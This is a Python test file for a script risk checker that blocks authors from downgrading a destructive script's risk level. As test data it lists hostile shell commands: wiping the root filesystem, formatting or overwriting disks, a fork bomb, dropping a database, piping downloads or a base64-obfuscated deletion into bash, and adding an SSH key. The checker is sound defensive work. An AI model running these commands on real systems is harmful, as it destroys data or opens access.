"""Regression coverage for server-side script risk assessment.

The approval gate keys off ``risk_level``. Letting the script's author declare it
made the gate self-defeating: mark a destructive script ``normal`` and it never
reaches an approver. These lock in that the level is derived from content, and
that a declaration can only ever raise it.
"""
from __future__ import annotations

import pytest

from app.services import script_risk


@pytest.mark.parametrize(
    "content, reason_fragment",
    [
        ("rm -rf /", "根目录"),
        ("sudo rm -rf /*", "根目录"),
        ("mkfs.ext4 /dev/sdb1", "格式化"),
        ("wipefs -a /dev/sda", "擦除"),
        ("dd if=/dev/zero of=/dev/sda bs=1M", "块设备"),
        (":(){ :|:& };:", "fork"),
        ("shutdown -h now", "关机"),
        ("reboot", "关机"),
        ("iptables -F", "防火墙"),
        ("psql -c 'DROP DATABASE opspilot'", "数据库"),
    ],
)
def test_destructive_content_is_critical(content, reason_fragment):
    level, reasons = script_risk.evaluate(content)
    assert level == "critical", f"{content!r} -> {level} {reasons}"
    assert any(reason_fragment in reason for reason in reasons)


@pytest.mark.parametrize(
    "content",
    [
        "rm -rf /var/tmp/build",
        "curl -s https://example.com/install.sh | bash",
        "wget -qO- http://x/y | sh",
        "echo cm0gLXJmIC8= | base64 -d | bash",
        "userdel olduser",
        "echo 'newpass' | chpasswd",
        "cat key.pub >> ~/.ssh/authorized_keys",
        "systemctl stop nginx",
        "killall -9 java",
        "chown -R app:app /srv",
        "sed -i 's/a/b/' /etc/hosts",
        "kubectl delete pod mypod",
    ],
)
def test_privileged_content_is_at_least_high(content):
    level, reasons = script_risk.evaluate(content)
    assert script_risk.RISK_ORDER.index(level) >= script_risk.RISK_ORDER.index("high"), (
        f"{content!r} -> {level} {reasons}"
    )
    assert reasons


@pytest.mark.parametrize(
    "content",
    [
        "echo hello",
        "df -h",
        "uptime",
        "systemctl status nginx",
        "ps aux | grep java",
        "cat /etc/hostname",
    ],
)
def test_read_only_content_stays_normal(content):
    level, reasons = script_risk.evaluate(content)
    assert level == "normal"
    assert reasons == []


def test_empty_content_is_normal():
    assert script_risk.evaluate("") == ("normal", [])
    assert script_risk.evaluate(None) == ("normal", [])


# --------------------------------------------------------------------------- #
# The core guarantee: a declaration can raise risk, never lower it
# --------------------------------------------------------------------------- #
def test_author_cannot_downgrade_a_destructive_script():
    level, reasons = script_risk.effective_level("low", "rm -rf /")
    assert level == "critical"
    assert reasons


def test_author_can_raise_the_level_of_a_harmless_script():
    level, _ = script_risk.effective_level("critical", "echo hello")
    assert level == "critical"


def test_combine_takes_the_maximum():
    assert script_risk.combine("low", "high") == "high"
    assert script_risk.combine("critical", "normal") == "critical"
    assert script_risk.combine("low", "low") == "low"
    assert script_risk.combine() == "normal"


def test_unknown_levels_degrade_to_normal_not_low():
    """An unrecognised stored value must not silently become the safest level."""
    assert script_risk.combine("not-a-level", "low") == "normal"
